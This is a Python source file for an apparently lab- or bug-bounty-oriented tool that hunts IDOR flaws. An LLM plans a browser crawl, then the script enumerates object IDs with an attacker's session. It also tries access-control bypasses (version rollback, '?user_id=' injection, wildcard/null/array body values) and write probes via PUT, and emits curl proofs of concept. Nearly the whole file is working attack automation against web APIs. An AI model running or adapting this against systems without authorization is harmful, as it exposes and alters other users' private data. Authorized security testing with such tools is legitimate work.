#!/usr/bin/env python3
"""
Autonomous IDOR hunter — LLM-augmented pipeline:

  1. CRAWL     : Playwright + LLM planner. The LLM observes interactive
                 elements each step and picks the most valuable action for
                 surfacing user-data API endpoints.
  2. CATALOG   : dedup by (method, normalized URL).
  3. EXTRACT   : deterministic regex (numeric/UUID) + LLM classifier for
                 semantic object references (e.g. /api/users/{username}).
  4. MUTATE    : auth swap, ID enumeration, semantic-ref swap,
                 method swap (PUT probe), version rollback.
  5. DIFF      : deterministic first; ambiguous 200s go to LLM triage.
  6. REPORT    : PoC + LLM severity estimate.

LLM is only used where judgment is needed; everything that can be
deterministic stays deterministic.

Usage:
  python lab_app.py                        # terminal 1
  python hunter_llm.py --target http://localhost:5050 \
      --user-a wiener:peter --user-b carlos:hunter2
"""

import argparse
import json
import re
from urllib.parse import urlparse, urljoin

import requests
from playwright.sync_api import sync_playwright

from llm_client import LLMClient
from hunter import (Record, signature, id_positions, mutate_path,
                    owner_of, foreign, SKIP_LINKS, NUM_RE, UUID_RE,
                    STATIC_EXT)

OTHER_NAMES = ["admin", "root", "user", "test"]


# ---------- capture (shared with deterministic hunter) ----------

def attach_capture(page, captured: dict, target: str):
    def on_response(resp):
        try:
            req = resp.request
            u = urlparse(resp.url)
            if u.path.endswith(STATIC_EXT):
                return
            if req.resource_type not in ("xhr", "fetch") and "/api/" not in u.path:
                return
            body = ""
            try:
                body = resp.body().decode("utf-8", errors="replace")[:4000]
            except Exception:
                pass
            rec = Record(req.method, resp.url, resp.status, body,
                         post_data=req.post_data or "")
            captured.setdefault(signature(rec.method, rec.url), rec)
        except Exception:
            pass
    page.on("response", on_response)


def list_elements(page):
    """Visible, labelled interactive elements -> [(index, tag, text, href)]."""
    out = []
    for i, el in enumerate(page.query_selector_all("button, a[href], input[type=submit]")):
        try:
            if not el.is_visible():
                continue
            tag = el.evaluate("e => e.tagName.toLowerCase()")
            text = (el.inner_text() or el.get_attribute("value") or "").strip()
            href = el.get_attribute("href") or ""
            if text and not SKIP_LINKS.search(text + " " + href):
                out.append((i, tag, text[:60], href))
        except Exception:
            continue
    return out


# ---------- Stage 1: LLM-planner crawl ----------

def llm_crawl(target, username, password, llm, max_steps=18):
    captured: dict[str, Record] = {}
    tried: set[str] = set()

    with sync_playwright() as p:
        browser = p.chromium.launch(headless=True)
        ctx = browser.new_context()
        page = ctx.new_page()
        attach_capture(page, captured, target)

        # deterministic login (don't burn LLM calls on the form)
        page.goto(target, wait_until="networkidle")
        page.fill('input[name="username"]', username)
        page.fill('input[name="password"]', password)
        page.click('button[type="submit"], input[type="submit"]')
        page.wait_for_load_state("networkidle")

        for step in range(max_steps):
            elements = list_elements(page)
            fresh = [(i, t, txt, h) for (i, t, txt, h) in elements
                     if f"{page.url}|{txt}" not in tried]
            if not fresh:
                break

            listing = "\n".join(f"[{n}] <{t}> {txt}" for n, (_, t, txt, _) in enumerate(fresh))
            answer = llm.chat(
                f"""You are a security tester exploring a web app to find API
endpoints that return USER-OWNED DATA (invoices, orders, transcripts,
profiles, documents). Ignore cosmetic/navigation-only elements.

Current page: {page.url}
Interactive elements:
{listing}

Pick the SINGLE most valuable element to click next.
Answer with ONLY the element number, or DONE if nothing is left worth clicking."""
            )
            m = re.search(r"\d+", answer)
            if not m or "DONE" in answer.upper():
                break
            idx = int(m.group(0))
            if idx >= len(fresh):
                break

            el_i, tag, text, href = fresh[idx]
            tried.add(f"{page.url}|{text}")
            print(f"      step {step+1}: LLM picks <{tag}> '{text}'")
            try:
                els = page.query_selector_all("button, a[href], input[type=submit]")
                before = page.url
                els[el_i].click(timeout=2000)
                page.wait_for_timeout(500)
                if href and page.url != before:
                    pass  # navigated — next loop observes the new page
            except Exception:
                continue

        cookies = {c["name"]: c["value"] for c in ctx.cookies()}
        browser.close()

    return list(captured.values()), cookies


# ---------- Stage 3: LLM object-reference classifier ----------

def llm_classify_refs(llm, catalog, usernames):
    """LLM finds object refs the regex missed (non-numeric path segments,
    query params, body fields). Returns {signature: [segment_values]}."""
    listing = "\n".join(f"{r.method} {r.path}" for r in catalog)
    data = llm.ask_json(
        f"""Here are API endpoints captured from a web app:
{listing}

Which PATH SEGMENTS or parameters look like OBJECT REFERENCES — values
that identify a specific resource (user, order, invoice, doc, id)?
Numeric ids are already handled; focus on NON-numeric ones like
usernames, slugs, emails.

Known usernames: {', '.join(usernames)}

Answer JSON: {{"<path>": ["<ref_value>", ...], ...}} or {{}} if none."""
    )
    return data if isinstance(data, dict) else {}


def semantic_mutations(path, ref_values, swap_pool):
    """Replace path segments equal to a known ref value with alternates."""
    out = []
    segs = path.split("/")
    for val in ref_values:
        for i, s in enumerate(segs):
            if s == val:
                for alt in swap_pool:
                    if alt != val:
                        out.append("/".join(segs[:i] + [alt] + segs[i + 1:]))
    return out


# ---------- Tier-1: bypass techniques (case library) ----------

IDENTITY_KEYS = ("owner", "username", "user", "name", "email", "account")


def is_foreign_body(body: str, attacker: str, real_identities: list) -> str | None:
    """Field-scoped foreign-identity check.
    'real_identities' = actual user names only (NOT generic probes like
    'user'/'test'/'root' — those free-text-match role strings and cause FPs).
    Requires residual non-empty data so echo-only responses stay clean."""
    try:
        d = json.loads(body)
    except Exception:
        d = None
    if not isinstance(d, (dict, list)) or not d:
        return None
    if isinstance(d, dict):
        for k in IDENTITY_KEYS:
            v = d.get(k)
            if (isinstance(v, str) and v.lower() != attacker.lower()
                    and attacker.lower() not in v.lower()):
                residual = {x: y for x, y in d.items() if x not in IDENTITY_KEYS}
                if any(residual.values()):
                    return f"field '{k}' = '{v}'"
        # dict-of-users shape: {"wiener": {...}, "carlos": {...}}
        for k, v in d.items():
            if k.lower() != attacker.lower() and isinstance(v, dict) and v:
                return f"foreign user record '{k}'"
    # nested/free-text — only distinctive real identities (e.g. shipping.name)
    for u in real_identities:
        if u != attacker and re.search(rf"\b{re.escape(u)}\b", body, re.I):
            return f"foreign identity '{u}'"
    return None


def is_own_body(body: str, attacker: str) -> bool:
    """Response clearly belongs to the attacker -> do NOT triage further."""
    try:
        d = json.loads(body)
    except Exception:
        return False
    if not isinstance(d, dict):
        return False
    for k in IDENTITY_KEYS:
        v = d.get(k)
        if isinstance(v, str) and attacker.lower() in v.lower():
            return True
    # single-key dict-of-self: {"carlos": {...}}
    if len(d) == 1 and attacker.lower() in d:
        return True
    return False


def tier1_bypass(target, catalog, cookies_b, attacker, usernames, llm):
    """Escalation: endpoints where the plain swap is blocked, plus
    technique cases that don't need blocking (param injection, version
    rollback). Mirrors case/skill.md selection."""
    findings = []
    seen = set()
    s = requests.Session()
    s.cookies.update(cookies_b)
    hdr = "; ".join(f"{k}={v}" for k, v in cookies_b.items())
    # free-text scanning only trusts real, distinctive identities
    real_ids = [u for u in usernames if u not in OTHER_NAMES]

    def emit(method, url, case_no, technique, resp):
        if resp.status_code != 200:
            return False
        key = (method, urlparse(url).path, case_no)
        if key in seen:
            return False
        why = is_foreign_body(resp.text, attacker, real_ids)
        if not why and not is_own_body(resp.text, attacker) and llm:
            ok, reason = llm_triage(llm, attacker, url, resp.text)
            if ok:
                why = f"llm: {reason}"
        if not why:
            return False
        seen.add(key)
        findings.append({
            "severity": "HIGH", "type": "IDOR",
            "endpoint": f"{method} {urlparse(url).path}",
            "technique": f"case #{case_no}: {technique}",
            "evidence": f"'{attacker}' {method} bypassed check — {why}",
            "poc": f"curl -X {method} -b '{hdr}' '{url}'",
            "snippet": resp.text[:200], "triage": why.split(':')[0]})
        print(f"      🚨 TIER-1 case #{case_no}: {method} {urlparse(url).path} — {technique}")
        return True

    for rec in catalog:
        path = rec.path

        # case #8 — version rollback: only when higher-version swap is blocked
        m = re.search(r"/v(\d+)/", path)
        if m and int(m.group(1)) > 1:
            try:
                blocked = s.get(rec.url, timeout=5)
            except Exception:
                blocked = None
            if blocked is not None and blocked.status_code in (401, 403):
                for alt_v in range(1, int(m.group(1))):
                    alt_path = path.replace(f"/v{m.group(1)}/", f"/v{alt_v}/")
                    for i in id_positions(alt_path):
                        base = int(alt_path.split("/")[i]) if NUM_RE.match(alt_path.split("/")[i]) else 0
                        for cid in sorted({base - 1, base + 1, *range(base - 3, base + 6)}):
                            if cid <= 0:
                                continue
                            url = target + mutate_path(alt_path, i, cid)
                            try:
                                r = s.get(url, timeout=5)
                            except Exception:
                                continue
                            if emit("GET", url, 8, "API version downgrade", r):
                                break
                        else:
                            continue
                        break

        # case #2 — param injection on GET endpoints with no path id
        if rec.method == "GET" and not id_positions(path):
            for u in usernames:
                if u == attacker:
                    continue
                url = f"{target}{path}?user_id={u}"
                try:
                    r = s.get(url, timeout=5)
                except Exception:
                    continue
                emit("GET", url, 2, "parameter injection ?user_id=", r)

        # cases #4/#9/#10 — JSON body ref bypass (array/null/wildcard)
        if rec.method in ("POST", "PUT") and rec.post_data:
            try:
                body = json.loads(rec.post_data)
            except Exception:
                body = None
            if isinstance(body, dict):
                for k, v in body.items():
                    if not (k == "id" or k.endswith("_id")):
                        continue
                    for cand in usernames:
                        if cand == attacker:
                            continue
                        try:
                            plain = s.post(target + path, json={**body, k: cand}, timeout=5)
                        except Exception:
                            continue
                        if plain.status_code == 200:
                            emit("POST", target + path, 1, "direct substitution", plain)
                        elif plain.status_code in (401, 403):
                            for val, no in (("*", 9), (None, 10), ([cand], 4)):
                                try:
                                    r = s.post(target + path, json={**body, k: val}, timeout=5)
                                except Exception:
                                    continue
                                emit("POST", target + path, no,
                                     {9: "wildcard value", 10: "null value",
                                      4: "array wrapping"}[no], r)
    return findings


# ---------- Stage 5: LLM triage for ambiguous responses ----------

def llm_triage(llm, attacker, url, body):
    """Deterministic foreign() couldn't decide -> ask LLM.
    Returns (is_foreign, reason)."""
    data = llm.ask_json(
        f"""A security test logged in as user '{attacker}' received this
API response:

GET {url}
{body[:800]}

Does this response expose data belonging to a DIFFERENT user than
'{attacker}'? Look for names, emails, addresses, payment data that
aren't theirs. Answer JSON:
{{"foreign": true/false, "owner_hint": "<name or null>", "reason": "<short>"}}"""
    )
    if isinstance(data, dict) and "foreign" in data:
        return bool(data["foreign"]), f"{data.get('owner_hint')} — {data.get('reason', '')}"
    return False, "llm-unparseable"


# ---------- Stage 4+5: mutation engine + differ ----------

def hunt(target, catalog, cookies_b, attacker, victim, llm, id_ranges):
    s = requests.Session()
    s.cookies.update(cookies_b)
    findings, protected = [], []
    seen_findings = set()

    def record(endpoint, evidence, poc, snippet, triage, sev="HIGH"):
        key = (endpoint, evidence[:40])
        if key in seen_findings:
            return
        seen_findings.add(key)
        findings.append({"severity": sev, "type": "IDOR", "endpoint": endpoint,
                         "evidence": evidence, "poc": poc, "snippet": snippet,
                         "triage": triage})

    def triage_and_record(method, murl, resp, cid):
        ep = signature(method, murl).replace("{N}", str(cid))
        if resp.status_code in (401, 403):
            protected.append(murl)
            return False
        if resp.status_code != 200:
            return False
        o = owner_of(resp.text)
        cookie_hdr = "; ".join(f"{k}={v}" for k, v in cookies_b.items())
        if o and foreign(resp.text, attacker):
            record(ep, f"'{attacker}' {method} object {cid} owned by '{o}'",
                   f"curl -X {method} -b '{cookie_hdr}' '{murl}'",
                   resp.text[:200], "deterministic")
            return True
        if not o:
            if not llm:
                return False
            is_f, reason = llm_triage(llm, attacker, murl, resp.text)
            if is_f:
                record(ep, f"'{attacker}' {method} object {cid}: {reason}",
                       f"curl -X {method} -b '{cookie_hdr}' '{murl}'",
                       resp.text[:200], "llm")
                return True
        return False

    # -- numeric/UUID id enumeration (deterministic) --
    for rec in catalog:
        if rec.method != "GET":
            continue
        for i in id_positions(rec.path):
            seg = rec.path.split("/")[i]
            base = int(seg) if NUM_RE.match(seg) else 0
            cands = set()
            for lo, hi in id_ranges:
                cands.update(range(lo, hi))
            cands.update({base - 1, base + 1})
            cands.discard(base)
            confirmed_ep = None
            for cid in sorted(cands):
                murl = target + mutate_path(rec.path, i, cid)
                try:
                    r = s.get(murl, timeout=5)
                except Exception:
                    continue
                if triage_and_record("GET", murl, r, cid):
                    confirmed_ep = mutate_path(rec.path, i, "{ID}")
                    break
            # method swap only on confirmed read-IDOR endpoints
            if confirmed_ep:
                wurl = target + mutate_path(rec.path, i, cid)
                try:
                    w = s.put(wurl, json={"probe": "idor_write_test"}, timeout=5)
                    if w.status_code in (200, 204):
                        record(signature("PUT", wurl).replace("{N}", str(cid)),
                               f"'{attacker}' WROTE foreign object {cid} (write-IDOR)",
                               f"curl -X PUT -b '...' -d '{{\"probe\":1}}' '{wurl}'",
                               w.text[:200], "deterministic", "HIGH+")
                except Exception:
                    pass

    return findings, protected


# ---------- Stage 6: severity estimation ----------

def llm_severity(llm, findings):
    if not findings:
        return
    listing = "\n".join(
        f"{i}. {f['endpoint']} | {f['evidence']} | data: {f['snippet'][:120]}"
        for i, f in enumerate(findings))
    data = llm.ask_json(
        f"""Rate each IDOR finding for a bug bounty report.
{listing}

JSON array, same order, echo the endpoint:
[{{"endpoint":"<exact endpoint string>","severity":"LOW|MEDIUM|HIGH|CRITICAL","why":"<10 words>"}}]"""
    )
    if isinstance(data, list):
        by_ep = {str(e.get("endpoint")): e for e in data if isinstance(e, dict)}
        for f in findings:
            est = by_ep.get(f["endpoint"]) or (data[findings.index(f)] if findings.index(f) < len(data) else {})
            if isinstance(est, dict) and est.get("severity"):
                f["severity"] = est["severity"]
                f["severity_why"] = est.get("why", "")


# ---------- main ----------

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True)
    ap.add_argument("--user-a", required=True, help="victim user:pass")
    ap.add_argument("--user-b", required=True, help="attacker user:pass")
    ap.add_argument("--llm-url", default="http://localhost:11434/v1")
    ap.add_argument("--llm-model", default="qwen3:8b")
    ap.add_argument("--no-llm", action="store_true", help="deterministic only")
    args = ap.parse_args()

    va, _ = args.user_a.split(":", 1)
    vb, pb = args.user_b.split(":", 1)
    target = args.target.rstrip("/")

    llm = LLMClient(args.llm_url, args.llm_model)
    llm_on = not args.no_llm and llm.available()
    print(f"[0] LLM {'ON  (' + args.llm_model + ' @ ' + args.llm_url + ')' if llm_on else 'OFF (deterministic fallback)'}")

    print(f"\n[1] CRAWL as victim '{va}' ({'LLM planner' if llm_on else 'exhaustive'}) ...")
    if llm_on:
        catalog, cookies_a = llm_crawl(target, va, args.user_a.split(':', 1)[1], llm)
    else:
        from hunter import login_and_crawl
        catalog, cookies_a = login_and_crawl(target, va, args.user_a.split(':', 1)[1])
    for r in catalog:
        print(f"      captured: {r.method} {r.path} -> {r.status}")

    print(f"\n[2] AUTH as attacker '{vb}' + catalog ...")
    if llm_on:
        _, cookies_b = llm_crawl(target, vb, pb, llm, max_steps=6)
    else:
        from hunter import login_and_crawl
        _, cookies_b = login_and_crawl(target, vb, pb)

    print(f"\n[3] OBJECT-REF EXTRACTION ...")
    det = {r.signature or signature(r.method, r.path): [r.path.split("/")[i]
           for i in id_positions(r.path)]
           for r in catalog if r.method == "GET" and id_positions(r.path)}
    for k, v in det.items():
        print(f"      regex: {k}  refs={v}")

    sem_refs = {}
    if llm_on:
        sem_refs = llm_classify_refs(llm, catalog, [va, vb] + OTHER_NAMES)
        for k, v in sem_refs.items():
            print(f"      llm:   {k}  refs={v}")

    print(f"\n[4] MUTATE + DIFF (swap auth, enumerate, method swap) ...")
    id_ranges = [(1, 8), (100, 107), (200, 207)]
    findings, protected = hunt(target, catalog, cookies_b, vb, va,
                               llm if llm_on else None, id_ranges)

    # semantic-ref mutations (username swap etc.)
    if sem_refs:
        s = requests.Session()
        s.cookies.update(cookies_b)
        pool = [va, vb] + OTHER_NAMES
        for sig_key, ref_vals in sem_refs.items():
            # LLM may return "GET /api/x", "/api/x", or "api/x" — normalize to path
            key_path = sig_key.split(" ")[-1]
            if not key_path.startswith("/"):
                key_path = "/" + key_path
            for rec in catalog:
                if rec.path != key_path:
                    continue
                for mpath in semantic_mutations(rec.path, ref_vals, pool):
                    murl = target + mpath
                    try:
                        r = s.get(murl, timeout=5)
                    except Exception:
                        continue
                    if r.status_code in (401, 403):
                        protected.append(murl)
                    elif r.status_code == 200 and foreign(r.text, vb):
                        findings.append({"severity": "HIGH", "type": "IDOR",
                                         "endpoint": f"GET {mpath}",
                                         "evidence": f"'{vb}' read '{mpath}' owned by '{owner_of(r.text)}'",
                                         "poc": f"curl -b '<attacker-session>' '{murl}'",
                                         "snippet": r.text[:200],
                                         "triage": "deterministic"})

    # Tier-1 escalation — bypass techniques on blocked/param/body endpoints
    print(f"      tier-1 escalation (case library) ...")
    findings += tier1_bypass(target, catalog, cookies_b, vb,
                             [va, vb] + OTHER_NAMES, llm if llm_on else None)

    for u in sorted(set(protected)):
        print(f"      PROTECTED  {u}")

    if llm_on:
        print(f"\n[5] LLM SEVERITY ESTIMATE ...")
        llm_severity(llm, findings)

    print()
    if findings:
        print(f"🚨 {len(findings)} finding(s):")
        for f in findings:
            print(f"   [{f['severity']}] {f['endpoint']}   (triage: {f['triage']})")
            print(f"        {f['evidence']}")
            if f.get("severity_why"):
                print(f"        severity: {f['severity_why']}")
            print(f"        PoC: {f['poc']}")
    else:
        print("✅ No IDOR found.")

    with open("idor_report_llm.json", "w") as fh:
        json.dump({"target": target, "attacker": vb, "llm": args.llm_model if llm_on else None,
                   "catalog": [r.__dict__ for r in catalog],
                   "semantic_refs": sem_refs, "findings": findings}, fh, indent=2)
    print("\nReport written to idor_report_llm.json")


if __name__ == "__main__":
    main()
